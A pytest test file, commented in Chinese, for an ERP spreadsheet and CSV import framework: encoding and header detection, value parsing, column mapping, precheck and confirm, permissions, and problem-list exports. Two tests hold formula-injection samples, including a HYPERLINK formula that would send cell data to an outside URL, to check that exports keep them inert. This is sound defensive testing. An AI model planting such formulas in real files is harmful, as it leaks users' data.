"""檔案匯入框架（子專案 2 §5.18 第 4 項）：編碼判斷、表頭辨識、值的通用正規化、匯入格式、
兩段式預檢與確認、問題清單下載。

測試內以 `register_kind` 登記一個只在測試中存在的 `test_numbers` 種類。
"""

import base64
import csv
import dataclasses
import io
import uuid
from collections.abc import Iterator
from datetime import date, timedelta
from decimal import Decimal
from typing import Any

import pytest
from fastapi.testclient import TestClient
from openpyxl import Workbook, load_workbook
from sqlalchemy import Engine, text
from sqlalchemy.exc import OperationalError
from sqlmodel import Session

from src.core import clock
from src.core.problem import Problem
from src.platform import commands
from src.platform.context import CommandContext
from src.platform.fileimport import kinds, reader, service
from src.platform.fileimport.entity import ImpBatchRow, ImpRowRow
from src.platform.fileimport.header import find_header_row, header_hash, normalize_header
from src.platform.fileimport.kinds import FieldDef, ImportKind, NormalizedRow, RowResult
from src.platform.fileimport.values import parse_date, parse_number
from tests.erp.helpers import ErpUser
from tests.prod_helpers import error

KIND = "test_numbers"
UPLOAD = f"/api/v1/imports/{KIND}/upload"
BATCHES = "/api/v1/imports/batches"

# 測試 precheck 讀的外部條件；commit 被呼叫時記下收到的列
STATE: dict[str, Any] = {"warn_code": None, "commits": []}


def _params(_ctx: CommandContext, body: dict[str, Any]) -> dict[str, Any]:
    if body:
        raise Problem(422, "payload_invalid", "參數不符")
    return {}


def _precheck(
    _ctx: CommandContext, _batch: ImpBatchRow, rows: list[NormalizedRow]
) -> list[RowResult]:
    out: list[RowResult] = []
    for row in rows:
        if row.values["qty"] < 0:
            out.append(RowResult(row.row_no, "error", "qty_negative", {"field": "qty"}))
        elif STATE["warn_code"] is not None and row.values["code"] == STATE["warn_code"]:
            out.append(RowResult(row.row_no, "warning", "flagged", {}))
    return out


def _commit(_ctx: CommandContext, batch: ImpBatchRow, rows: list[ImpRowRow]) -> str:
    STATE["commits"].append(sorted(r.row_no for r in rows))
    return str(batch.id)


TEST_KIND = ImportKind(
    kind=KIND,
    module="inventory",
    permission="inventory:write",
    read_permission="inventory:read",
    label="測試數量",
    fields=(
        FieldDef("code", "商品編號", True, "text"),
        FieldDef("qty", "數量", True, "number"),
        FieldDef("pay", "付款方式", False, "enum", ("cash", "card", "other")),
    ),
    max_rows=50,
    params=_params,
    precheck=_precheck,
    commit=_commit,
    messages={"qty_negative": "數量不能是負數"},
)


@pytest.fixture
def test_kind(monkeypatch: pytest.MonkeyPatch) -> Iterator[None]:
    monkeypatch.setattr(commands, "_COMMANDS", dict(commands._COMMANDS))
    monkeypatch.setattr(commands, "_PRODUCTION_ACTIONS", set(commands._PRODUCTION_ACTIONS))
    monkeypatch.setattr(kinds, "_KINDS", dict(kinds._KINDS))
    kinds.register_kind(TEST_KIND)
    STATE["warn_code"] = None
    STATE["commits"] = []
    yield


def _csv(rows: list[list[str]], encoding: str = "utf-8-sig") -> bytes:
    buf = io.StringIO()
    csv.writer(buf, lineterminator="\r\n").writerows(rows)
    return buf.getvalue().encode(encoding)


def _xlsx(rows: list[list[Any]], field_keys: list[str] | None = None) -> bytes:
    wb = Workbook()
    ws = wb.active
    assert ws is not None
    ws.title = "銷售"
    for row in rows:
        ws.append(row)
    if field_keys is not None:
        hidden = wb.create_sheet("_fields")
        hidden.append(field_keys)
        hidden.sheet_state = "hidden"
    buf = io.BytesIO()
    wb.save(buf)
    return buf.getvalue()


def _upload(user: ErpUser, data: bytes, file_name: str = "sales.csv") -> str:
    res = user.post(
        UPLOAD,
        {
            "file_name": file_name,
            "content_base64": base64.b64encode(data).decode(),
            "params": {},
        },
    )
    assert res.status_code == 200, res.text
    return res.json()["result"]


def _batch(user: ErpUser, batch_id: str) -> dict[str, Any]:
    return user.ok(user.get(f"{BATCHES}/{batch_id}"))


def _add_member(engine: Engine, user: ErpUser, company: str, role: str) -> None:
    with engine.begin() as conn:
        conn.execute(
            text(
                "INSERT INTO membership (company_id, account_id, status, joined_at) "
                "VALUES (:c, :a, 'active', now())"
            ),
            {"c": company, "a": user.account_id},
        )
        conn.execute(
            text("INSERT INTO membership_role (company_id, account_id, role) VALUES (:c, :a, :r)"),
            {"c": company, "a": user.account_id, "r": role},
        )
    user.company_id = company


LABELED = [["商品編號", "數量", "付款方式"], ["A1", "3", "cash"], ["A2", "1,200", "card"]]


# --- 讀檔、表頭與值 --------------------------------------------------------------------


def test_read_utf8_bom_and_big5():
    rows = [["商品編號", "數量", "備註"], ["A1", "3", "臺灣　門市"]]
    utf8 = reader.read_table(_csv(rows, "utf-8-sig"), "a.csv")
    big5 = reader.read_table(_csv(rows, "cp950"), "a.CSV")
    assert utf8.rows == big5.rows == rows
    assert (utf8.encoding, big5.encoding) == ("utf-8", "cp950")

    rnd = __import__("random").Random(4)
    noise = bytes(rnd.randrange(256) for _ in range(2000))
    for data, name in ((noise, "a.csv"), (noise, "a.xlsx"), (b"a,b\r\n", "a.txt")):
        with pytest.raises(Problem) as exc:
            reader.read_table(data, name)
        assert (exc.value.status, exc.value.code) == (422, "file_encoding")
    assert "CSV UTF-8" in exc.value.message


def test_read_xlsx_and_template_sheet(owner: ErpUser, test_kind: None):
    data = _xlsx(
        [["說明：每列一筆", None, None], ["品號", "件數", "付款"], ["A1", 3, "cash"]],
        field_keys=["code", "qty", "pay"],
    )
    table = reader.read_table(data, "sales.xlsx")
    assert table.encoding == "xlsx"
    assert table.field_keys == ["code", "qty", "pay"]
    assert table.rows[2] == ["A1", "3", "cash"]

    owner.ready()
    batch = _batch(owner, _upload(owner, data, "sales.xlsx"))
    assert batch["status"] == "checked"
    assert batch["encoding"] == "xlsx"
    assert batch["header_row"] == 1
    assert batch["mapping"] == {"code": 0, "qty": 1, "pay": 2}
    assert batch["summary"] == {"ok": 1, "warning": 0, "error": 0, "existing": 0}


def test_header_detection_and_normalization():
    rows = [
        ["門市銷售匯出", "", ""],
        ["匯出時間 2026/11/04", "", ""],
        ["＊商品 編號 ", "數量", "金額"],
        ["A1", "3", "100"],
    ]
    assert find_header_row(rows) == 2
    # 有數字的列不是表頭，即使非空儲存格較多
    assert find_header_row([["1", "2", "3"], ["品號", "數量", ""]]) == 1
    assert normalize_header("＊商品 編號 ") == normalize_header("商品 編號")
    assert normalize_header("  ＡＢＣ　 數量 *") == "abc 數量"
    assert header_hash(["＊商品 編號", "數量"]) == header_hash(["商品  編號", "數量 "])
    assert header_hash(["商品編號", "數量"]) != header_hash(["數量", "商品編號"])


def test_values():
    assert parse_number("NT$1,234") == Decimal(1234)
    assert parse_number("(100)") == Decimal(-100)
    assert parse_number("-100") == Decimal(-100)
    assert parse_number("＄１，２００．５") == Decimal("1200.5")
    assert parse_number("") is None
    assert parse_number("abc") is None
    assert parse_number("1e5") is None
    assert parse_date("2026-11-04") == date(2026, 11, 4)
    assert parse_date("2026/11/4") == date(2026, 11, 4)
    assert parse_date("115/11/04") == date(2026, 11, 4)
    assert parse_date("1151104") == date(2026, 11, 4)
    # Excel 日期序號只接受 XLSX 的數字儲存格（serial=True）；文字的數字不是日期
    assert parse_date("46000", serial=True) == date(2025, 12, 9)
    assert parse_date("46000") is None
    assert parse_date("3") is None
    assert parse_date("2026-11-04 00:00:00") == date(2026, 11, 4)
    assert parse_date("115/02/30") is None
    assert parse_date("abc") is None


# --- 匯入格式 --------------------------------------------------------------------------


def test_mapping_saved_and_reused(owner: ErpUser, test_kind: None):
    owner.ready()
    first = _upload(owner, _csv([["品號", "件數", "付款"], ["A1", "3", "現金"]]))
    batch = _batch(owner, first)
    assert batch["status"] == "needs_mapping"
    assert batch["headers"] == ["品號", "件數", "付款"]
    assert batch["unmapped_required"] == ["code", "qty"]

    res = owner.post(
        f"{BATCHES}/{first}/mapping",
        {
            "header_row": 0,
            "columns": {"code": 0, "qty": 1, "pay": 2},
            "enum_values": {"pay": {"現金": "cash"}},
        },
    )
    assert res.status_code == 200, res.text
    batch = _batch(owner, first)
    assert batch["status"] == "checked"
    assert batch["unmapped_required"] == []
    assert batch["summary"]["ok"] == 1

    # 同一個表頭再上傳：直接套用公司已存的匯入格式；沒設定過的付款值是錯誤
    again = _upload(
        owner, _csv([["品號 ", "件數", "付款"], ["B1", "2", "現金"], ["B2", "1", "刷卡"]])
    )
    batch = _batch(owner, again)
    assert batch["status"] == "checked"
    assert batch["mapping"] == {"code": 0, "qty": 1, "pay": 2}
    bad = [r for r in batch["rows"] if r["level"] == "error"]
    assert [(r["row_no"], r["code"]) for r in bad] == [(3, "enum_unmapped")]
    assert bad[0]["params"]["field"] == "pay"
    assert batch["enum_unmapped"] == {"pay": ["刷卡"]}

    # 不合法的設定
    for body in (
        {"header_row": 0, "columns": {"nope": 0}, "enum_values": {}},
        {"header_row": 0, "columns": {"code": 0, "qty": 0}, "enum_values": {}},
        {"header_row": 0, "columns": {"code": 9}, "enum_values": {}},
        {"header_row": 0, "columns": {"code": 0}, "enum_values": {"pay": {"刷卡": "bitcoin"}}},
    ):
        assert error(owner.post(f"{BATCHES}/{again}/mapping", body)) == (422, "payload_invalid")


def test_exact_header_match_and_field_errors(owner: ErpUser, test_kind: None):
    """表頭完全等於欄位名稱或內部鍵就辨識；必填、數字、列舉的問題由框架判斷。"""
    owner.ready()
    rows = [["CODE", "數量 ", "付款方式"], ["A1", "abc", "cash"], ["", "1", ""], ["A3", "2", ""]]
    batch = _batch(owner, _upload(owner, _csv(rows)))
    assert batch["status"] == "checked"
    assert batch["mapping"] == {"code": 0, "qty": 1, "pay": 2}
    # rows 只列出有狀況（或略過）的列，ok 的列只算在 summary 與 counts
    got = {r["row_no"]: (r["level"], r["code"]) for r in batch["rows"]}
    assert got == {2: ("error", "number_invalid"), 3: ("error", "required_missing")}
    assert batch["summary"] == {"ok": 1, "warning": 0, "error": 2, "existing": 0}
    assert batch["counts"] == {"total": 3, "skipped": 0}
    assert batch["preview"][0] == ["A1", "abc", "cash"]


def test_mapping_order_saved_format_then_exact(owner: ErpUser, test_kind: None):
    """順序：範本 → 公司已存的匯入格式 → 格式沒涵蓋的欄位以表頭完全相等補上 → 使用者點選。"""
    owner.ready()
    header = ["品號", "數量", "付款", "備註"]
    first = _upload(owner, _csv([header, ["A1", "3", "cash", "x"]]))
    assert _batch(owner, first)["unmapped_required"] == ["code"]
    # 使用者只設定了 code（部分設定）
    res = owner.post(
        f"{BATCHES}/{first}/mapping", {"header_row": 0, "columns": {"code": 0}, "enum_values": {}}
    )
    assert res.status_code == 200, res.text
    assert _batch(owner, first)["status"] == "needs_mapping"

    # 再上傳同一個表頭：格式給 code，表頭完全相等補上 qty，不會卡在 needs_mapping
    again = _batch(owner, _upload(owner, _csv([header, ["A2", "1", "cash", "y"]])))
    assert again["status"] == "checked"
    assert again["mapping"] == {"code": 0, "qty": 1}

    # 種類之後新增的欄位：舊格式沒有它，仍以表頭完全相等辨識
    kinds.register_kind(
        dataclasses.replace(
            TEST_KIND, fields=(*TEST_KIND.fields, FieldDef("note", "備註", False, "text"))
        )
    )
    later = _batch(owner, _upload(owner, _csv([header, ["A3", "1", "cash", "z"]])))
    assert later["mapping"] == {"code": 0, "qty": 1, "note": 3}


def test_xlsx_extra_sheets_and_uncompressed_size(
    owner: ErpUser, test_kind: None, monkeypatch: pytest.MonkeyPatch
):
    """XLSX 只能有資料頁與 `_fields`；解壓後總大小超過上限 422（防止壓縮炸彈）。"""
    wb = Workbook()
    ws = wb.active
    assert ws is not None
    ws.append(["商品編號", "數量"])
    ws.append(["A1", 1])
    wb.create_sheet("其他").append(["x"] * 10)
    buf = io.BytesIO()
    wb.save(buf)
    with pytest.raises(Problem) as exc:
        reader.read_table(buf.getvalue(), "a.xlsx")
    assert (exc.value.status, exc.value.code) == (422, "file_structure")
    assert "工作表" in exc.value.message

    owner.ready()
    res = owner.post(
        UPLOAD,
        {
            "file_name": "a.xlsx",
            "content_base64": base64.b64encode(buf.getvalue()).decode(),
            "params": {},
        },
    )
    assert error(res) == (422, "file_structure")

    assert reader.MAX_UNCOMPRESSED_BYTES == 200 * 1024 * 1024
    monkeypatch.setattr(reader, "MAX_UNCOMPRESSED_BYTES", 1000)
    with pytest.raises(Problem) as exc:
        reader.read_table(_xlsx([["商品編號", "數量"], ["A1", 1]]), "a.xlsx")
    assert (exc.value.status, exc.value.code) == (422, "file_structure")


def test_xlsx_serial_dates_only_from_numeric_cells(owner: ErpUser, monkeypatch: pytest.MonkeyPatch):
    monkeypatch.setattr(commands, "_COMMANDS", dict(commands._COMMANDS))
    monkeypatch.setattr(commands, "_PRODUCTION_ACTIONS", set(commands._PRODUCTION_ACTIONS))
    monkeypatch.setattr(kinds, "_KINDS", dict(kinds._KINDS))
    kinds.register_kind(
        dataclasses.replace(
            TEST_KIND,
            fields=(
                FieldDef("code", "商品編號", True, "text"),
                FieldDef("day", "日期", True, "date"),
            ),
            precheck=lambda _c, _b, _r: [],
        )
    )
    owner.ready()
    rows: list[list[Any]] = [["商品編號", "日期"], ["A1", 46000], ["A2", "46000"]]
    batch = _batch(owner, _upload(owner, _xlsx(rows), "a.xlsx"))
    assert [(r["row_no"], r["code"]) for r in batch["rows"]] == [(3, "date_invalid")]
    csv_batch = _batch(owner, _upload(owner, _csv([["商品編號", "日期"], ["A1", "46000"]])))
    assert [r["code"] for r in csv_batch["rows"]] == ["date_invalid"]


def _company_locked(engine: Engine, company_id: str) -> bool:
    """另開連線以 NOWAIT 試鎖公司列：鎖不到就是命令正持有公司列鎖。"""
    with engine.connect() as conn:
        try:
            conn.execute(
                text("SELECT id FROM workspace WHERE id = :c FOR UPDATE NOWAIT"), {"c": company_id}
            )
            return False
        except OperationalError:
            return True
        finally:
            conn.rollback()


def test_parsing_outside_company_lock(
    owner: ErpUser, test_kind: None, prod_engine: Engine, monkeypatch: pytest.MonkeyPatch
):
    """解碼、讀檔、找表頭與 sha256 在取得公司列鎖之前完成；handler 只套用格式並寫入。"""
    owner.ready()
    company = owner.company_id or ""
    seen: dict[str, list[bool]] = {"read": [], "params": []}
    real_read = reader.read_table

    def spy_read(*args: Any, **kw: Any) -> reader.Table:
        seen["read"].append(_company_locked(prod_engine, company))
        return real_read(*args, **kw)

    def spy_params(ctx: CommandContext, body: dict[str, Any]) -> dict[str, Any]:
        seen["params"].append(_company_locked(prod_engine, company))
        return _params(ctx, body)

    monkeypatch.setattr(reader, "read_table", spy_read)
    kinds.register_kind(dataclasses.replace(TEST_KIND, params=spy_params))
    batch_id = _upload(owner, _csv([["品號", "數量"], ["A1", "1"]]))
    # 上傳參數的檢查需要讀業務資料，在鎖內（同時證明這個探測真的看得到鎖）
    assert seen == {"read": [False], "params": [True]}
    res = owner.post(
        f"{BATCHES}/{batch_id}/mapping",
        {"header_row": 0, "columns": {"code": 0, "qty": 1}, "enum_values": {}},
    )
    assert res.status_code == 200, res.text
    assert seen["read"] == [False, False]


def test_prepare_only_after_membership_and_permission(
    erp_app: TestClient,
    prod_engine: Engine,
    owner: ErpUser,
    test_kind: None,
    monkeypatch: pytest.MonkeyPatch,
):
    """鎖外的解析只在成員資格、命令權限與模組閘都通過之後才執行：非成員 404
    company_missing、沒有權限 403 permission_denied，兩者都不會讀檔。"""
    owner.ready()
    company = owner.company_id or ""
    calls: list[str] = []
    real_read = reader.read_table

    def spy_read(data: bytes, file_name: str, **kw: Any) -> reader.Table:
        calls.append(file_name)
        return real_read(data, file_name, **kw)

    monkeypatch.setattr(reader, "read_table", spy_read)
    corrupt = {
        "file_name": "bad.xlsx",
        "content_base64": base64.b64encode(b"not a zip").decode(),
        "params": {},
    }
    stranger = ErpUser(erp_app.app, prod_engine, "stranger@example.com")
    stranger.ready(tax_id="53100003")
    assert error(stranger.post(UPLOAD, corrupt, company=company)) == (404, "company_missing")
    sales = ErpUser(erp_app.app, prod_engine, "sales@example.com")
    _add_member(prod_engine, sales, company, "sales")
    assert error(sales.post(UPLOAD, corrupt)) == (403, "permission_denied")
    assert calls == []
    # 通過檢查後才解析
    assert error(owner.post(UPLOAD, corrupt)) == (422, "file_encoding")
    assert calls == ["bad.xlsx"]


def test_mapping_prepare_scoped_to_company(
    erp_app: TestClient,
    prod_engine: Engine,
    owner: ErpUser,
    test_kind: None,
    monkeypatch: pytest.MonkeyPatch,
):
    """設定欄位時鎖外重讀原檔，只讀目前（已驗證）公司的批次。"""
    owner.ready()
    batch_id = _upload(owner, _csv([["品號", "數量"], ["A1", "1"]]))
    sources: list[Any] = []
    real_prepare = service.prepare_table

    def spy_prepare(k: ImportKind, source: Any) -> Any:
        sources.append(source)
        return real_prepare(k, source)

    monkeypatch.setattr(service, "prepare_table", spy_prepare)
    other = ErpUser(erp_app.app, prod_engine, "other2@example.com")
    other.ready(tax_id="53100003")
    body = {"header_row": 0, "columns": {"code": 0, "qty": 1}, "enum_values": {}}
    assert error(other.post(f"{BATCHES}/{batch_id}/mapping", body)) == (
        404,
        "import_batch_missing",
    )
    assert sources == [None]
    assert owner.post(f"{BATCHES}/{batch_id}/mapping", body).status_code == 200
    assert sources[1] is not None


def test_problems_xlsx_keeps_template_sheet(owner: ErpUser, test_kind: None):
    """範本檔的問題清單保留隱藏的 `_fields` 頁，修正後重新上傳仍以範本辨識欄位。"""
    owner.ready()
    data = _xlsx(
        [["品號", "件數", "付款"], ["A1", 3, "cash"], ["A2", -1, "cash"]], ["code", "qty", "pay"]
    )
    batch_id = _upload(owner, data, "sales.xlsx")
    res = owner.get(f"{BATCHES}/{batch_id}/problems")
    assert res.status_code == 200, res.text
    wb = load_workbook(io.BytesIO(res.content))
    assert wb.sheetnames[1] == "_fields"
    assert wb["_fields"].sheet_state == "hidden"
    assert [c.value for c in wb["_fields"][1]] == ["code", "qty", "pay"]
    again = _batch(owner, _upload(owner, res.content, "sales_fixed.xlsx"))
    assert again["mapping"] == {"code": 0, "qty": 1, "pay": 2}


# --- 兩段式確認 ------------------------------------------------------------------------


def test_confirm_rechecks(owner: ErpUser, test_kind: None):
    owner.ready()
    rows = [*LABELED, ["A3", "-1", "cash"]]
    batch_id = _upload(owner, _csv(rows))
    batch = _batch(owner, batch_id)
    assert batch["summary"] == {"ok": 2, "warning": 0, "error": 1, "existing": 0}

    # 預檢之後外部條件改變：確認時重跑預檢，結果不同 409 batch_changed
    STATE["warn_code"] = "A1"
    res = owner.post(f"{BATCHES}/{batch_id}/confirm")
    assert error(res) == (409, "batch_changed")
    assert res.json()["error"]["detail"]["summary"] == {
        "ok": 1,
        "warning": 1,
        "error": 1,
        "existing": 0,
    }
    assert STATE["commits"] == []

    assert owner.post(f"{BATCHES}/{batch_id}/recheck").status_code == 200
    assert _batch(owner, batch_id)["summary"]["warning"] == 1

    # 仍有未略過的錯誤列
    assert error(owner.post(f"{BATCHES}/{batch_id}/confirm")) == (409, "import_unresolved")

    res = owner.post(f"{BATCHES}/{batch_id}/skip", {"rows": [4], "skip": True})
    assert res.status_code == 200, res.text
    batch = _batch(owner, batch_id)
    assert [(r["row_no"], r["skipped"]) for r in batch["rows"]] == [(2, False), (4, True)]
    assert batch["counts"] == {"total": 3, "skipped": 1}
    res = owner.post(f"{BATCHES}/{batch_id}/confirm")
    assert res.status_code == 200, res.text
    assert res.json()["result"] == batch_id
    assert STATE["commits"] == [[2, 3]]
    assert _batch(owner, batch_id)["status"] == "committed"

    # 已匯入的批次不能再確認或修改
    assert error(owner.post(f"{BATCHES}/{batch_id}/confirm")) == (409, "import_committed")
    assert STATE["commits"] == [[2, 3]]

    # 稽核紀錄：命令有白話 label
    items = owner.ok(owner.get("/api/v1/company/audit?event=import.test_numbers.confirm"))["items"]
    assert [i["event_label"] for i in items] == ["確認匯入：測試數量"]


def test_same_file_previous_upload_hint(owner: ErpUser, test_kind: None):
    owner.ready()
    data = _csv(LABELED)
    first = _upload(owner, data)
    assert _batch(owner, first)["previous_upload"] is None
    second = _upload(owner, data)
    hint = _batch(owner, second)["previous_upload"]
    assert hint["by_name"] == "測試帳號"
    assert hint["at"]
    # 不同內容沒有提示
    other = _upload(owner, _csv([*LABELED, ["A9", "1", "cash"]]))
    assert _batch(owner, other)["previous_upload"] is None


def test_file_too_large(owner: ErpUser, test_kind: None):
    owner.ready()
    data = b"a" * (reader.MAX_FILE_BYTES + 1)
    res = owner.post(
        UPLOAD,
        {"file_name": "big.csv", "content_base64": base64.b64encode(data).decode(), "params": {}},
    )
    assert error(res) == (413, "file_too_large")
    # 列數超過種類宣告的上限
    many = _csv([["商品編號", "數量"], *[[f"A{i}", "1"] for i in range(TEST_KIND.max_rows + 1)]])
    res = owner.post(
        UPLOAD,
        {"file_name": "many.csv", "content_base64": base64.b64encode(many).decode(), "params": {}},
    )
    assert error(res) == (422, "payload_invalid")
    # base64 不合法
    res = owner.post(UPLOAD, {"file_name": "a.csv", "content_base64": "@@@", "params": {}})
    assert error(res) == (422, "payload_invalid")


def test_purge_expired_after_7_days(owner: ErpUser, test_kind: None, prod_engine: Engine):
    owner.ready()
    old = _upload(owner, _csv(LABELED))
    fresh = _upload(owner, _csv([*LABELED, ["A4", "1", "cash"]]))
    committed = _upload(owner, _csv([*LABELED, ["A5", "1", "cash"]]))
    assert owner.post(f"{BATCHES}/{committed}/confirm").status_code == 200
    with prod_engine.begin() as conn:
        conn.execute(
            text(
                "UPDATE imp_batch SET created_at = now() - interval '8 days', "
                "committed_at = committed_at - interval '8 days' WHERE id = ANY(:ids)"
            ),
            {"ids": [uuid.UUID(old), uuid.UUID(committed)]},
        )
    # 過期但還沒清除：視同不存在
    assert error(owner.get(f"{BATCHES}/{old}")) == (404, "import_batch_missing")
    with Session(prod_engine) as db:
        assert service.purge_expired(db, clock.utcnow()) == 1
        db.commit()
    with prod_engine.connect() as conn:
        left = conn.execute(text("SELECT id FROM imp_batch")).scalars().all()
        rows_left = dict(
            conn.execute(text("SELECT batch_id, count(*) FROM imp_row GROUP BY batch_id")).all()
        )
    # 確認超過 7 天的批次：列刪除、批次保留（同檔再上傳仍提示上次匯入）
    assert {str(i) for i in left} == {fresh, committed}
    assert {str(k): v for k, v in rows_left.items()} == {fresh: 3}
    again = _upload(owner, _csv([*LABELED, ["A5", "1", "cash"]]))
    assert _batch(owner, again)["previous_upload"] is not None
    assert service.RETENTION == timedelta(days=7)


def test_problems_download_has_explanation_column(owner: ErpUser, test_kind: None):
    owner.ready()
    rows = [*LABELED, ["A3", "-1", "cash"], ["A4", "x", "cash"], ["=1+1", "-2", "@cash"]]
    batch_id = _upload(owner, _csv(rows, "cp950"))
    res = owner.get(f"{BATCHES}/{batch_id}/problems")
    assert res.status_code == 200, res.text
    assert 'filename="problems.csv"' in res.headers["content-disposition"]
    got = list(csv.reader(io.StringIO(res.content.decode("utf-8-sig"))))
    assert got[0] == ["商品編號", "數量", "付款方式", "問題說明"]
    assert got[1][3] == ""
    assert got[3][3] == "數量不能是負數"
    assert "數量" in got[4][3]
    # 防公式注入：像公式的文字前面加 `'`，負數照原樣
    assert got[3][1] == "-1"
    assert got[5][:3] == ["'=1+1", "-2", "'@cash"]

    xlsx_rows: list[list[Any]] = [
        ["商品編號", "數量", "付款方式"],
        ["A1", 3, "cash"],
        ["A2", -1, "cash"],
    ]
    batch_id = _upload(owner, _xlsx(xlsx_rows), "sales.xlsx")
    res = owner.get(f"{BATCHES}/{batch_id}/problems")
    assert res.status_code == 200, res.text
    assert 'filename="problems.xlsx"' in res.headers["content-disposition"]
    wb = load_workbook(io.BytesIO(res.content))
    assert len(wb.worksheets) == 1
    ws = wb.worksheets[0]
    assert ws.cell(1, 4).value == "問題說明"
    assert ws.cell(3, 4).value == "數量不能是負數"
    assert ws.cell(3, 2).fill.fgColor.rgb.endswith("FFC7CE")
    assert ws.cell(2, 2).fill.fgColor.rgb in (None, "00000000")


def test_problems_xlsx_writes_formula_like_text_as_text(owner: ErpUser, test_kind: None):
    """上傳檔裡以 `=` 等開頭的文字寫回問題清單時仍是純文字，不會變成公式（T12 review I3）。"""
    owner.ready()
    formula = '=HYPERLINK("http://example.com/?"&A1,"點我")'
    data = _xlsx([["商品編號", "數量", "付款方式"], ["A1", 3, "cash"], ["A2", -1, "cash"]])
    wb = load_workbook(io.BytesIO(data))
    cell = wb.active["A3"]
    cell.value = formula
    cell.data_type = "s"  # 上傳檔裡是文字（不是公式）
    buf = io.BytesIO()
    wb.save(buf)
    batch_id = _upload(owner, buf.getvalue(), "sales.xlsx")
    res = owner.get(f"{BATCHES}/{batch_id}/problems")
    assert res.status_code == 200, res.text
    out = load_workbook(io.BytesIO(res.content)).worksheets[0]["A3"]
    assert (out.value, out.data_type) == (formula, "s")


def test_import_permission(
    erp_app: TestClient, prod_engine: Engine, owner: ErpUser, test_kind: None
):
    owner.ready()
    batch_id = _upload(owner, _csv(LABELED))
    sales = ErpUser(erp_app.app, prod_engine, "sales@example.com")
    _add_member(prod_engine, sales, owner.company_id or "", "sales")
    res = sales.post(
        UPLOAD,
        {
            "file_name": "a.csv",
            "content_base64": base64.b64encode(_csv(LABELED)).decode(),
            "params": {},
        },
    )
    assert error(res) == (403, "permission_denied")
    assert error(sales.post(f"{BATCHES}/{batch_id}/confirm")) == (403, "permission_denied")
    # 讀取權限 inventory:read 所有角色都有
    assert _batch(sales, batch_id)["status"] == "checked"
    # 未登記的種類
    res = owner.post("/api/v1/imports/nope/upload", {"file_name": "a.csv", "content_base64": ""})
    assert error(res) == (404, "not_available_in_production")
    # 別家公司看不到這個批次
    other = ErpUser(erp_app.app, prod_engine, "other@example.com")
    other.ready(tax_id="53100003")
    assert error(other.get(f"{BATCHES}/{batch_id}")) == (404, "import_batch_missing")


def test_imports_absent_in_simulation(client: TestClient):
    assert client.get(f"{BATCHES}/{uuid.uuid4()}").status_code == 404


def test_message_falls_back_to_row_message_param():
    """沒有範本的代碼（例如之後的子專案登記的單據日期檢查）用列參數的白話 `message`。"""
    from src.platform.fileimport.kinds import ImportKind, message

    k = ImportKind.__new__(ImportKind)
    object.__setattr__(k, "messages", {})
    assert message(k, "gl_locked_x", {"message": "總帳已鎖定"}) == "總帳已鎖定"
    assert message(k, "unknown_code", {}) == "unknown_code"
